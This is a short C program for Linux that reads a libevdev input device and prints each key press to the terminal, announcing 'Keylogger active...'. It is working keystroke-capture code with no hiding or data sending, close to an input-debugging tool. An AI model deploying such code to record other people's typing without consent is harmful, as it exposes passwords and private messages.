#include <stdio.h>
#include <fcntl.h>
#include <stdlib.h>
#include <unistd.h>
#include <linux/input.h>
#include <libevdev-1.0/libevdev/libevdev.h>


int main(int argc, char **argv)
{
    if (argc != 2) {
        printf("Usage: %s <event-file>\n", argv[0]);
        exit(EXIT_FAILURE);
    }

    int fd = open(argv[1], O_RDONLY);
    if (fd == -1) {
        perror("open");
        exit(EXIT_FAILURE);
    }

    struct libevdev *dev = NULL;
    if (libevdev_new_from_fd(fd, &dev) < 0) {
        perror("libevdev_new_from_fd");
        exit(EXIT_FAILURE);
    }

    printf("Keylogger active...\n");

    struct input_event ie;

    while (1) {
        ssize_t bytes_read = read(fd, &ie, sizeof(ie));
        if (bytes_read < 0) {
            perror("read");
            exit(EXIT_FAILURE);
        }
        if (bytes_read != sizeof(ie)) continue;

        // Detect key presses
        if (ie.type == EV_KEY && ie.value == 1) {
            const char *key_name = libevdev_event_code_get_name(EV_KEY, ie.code);
            if (key_name)
                printf("Key pressed: %s\n", key_name);
            else
                printf("Unknown key pressed: code %d\n", ie.code);

            fflush(stdout);
        }
    }

    libevdev_free(dev);
    close(fd);
    return 0;
}
